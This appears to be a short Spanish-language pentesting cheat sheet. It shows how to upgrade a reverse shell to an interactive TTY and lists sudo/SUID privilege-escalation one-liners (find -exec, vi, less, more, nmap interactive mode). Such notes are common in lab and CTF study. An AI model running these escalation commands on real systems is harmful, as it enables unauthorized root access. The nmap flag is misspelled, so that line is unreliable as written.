# Reverse shells
## Shells más estables e interactivas:
**En Reverse Shell (a veces basta con únicamente este primer paso)**

`python -c 'import pty; pty.spawn("/bin/bash")'`

`(Ctrl-Z)`

**En Kali**

`stty -a`

`stty raw -echo`

`fg`

**En reverse shell**

`reset`

`export SHELL=bash`

`export TERM=xterm-256color`

`stty rows <num> columns <cols>`

`alias ll='ls -lAh --color=auto'`

# Escalar privilegios:
## En caso de haber otorgado permisos SUID a cosas que no deberían, probar los siguientes ejemplos:
`sudo find /etc -exec sh -i \;`

-----------------------------

`sudo vi`

`:shell`

-----------------------------

`sudo less file.txt`

`!bash`

-----------------------------

`sudo more long_file.txt`

`!bash`

-----------------------------

En versiones de la 2.02 a la 5.21 de nmap:

`nmap --iteractive`

`!sh`

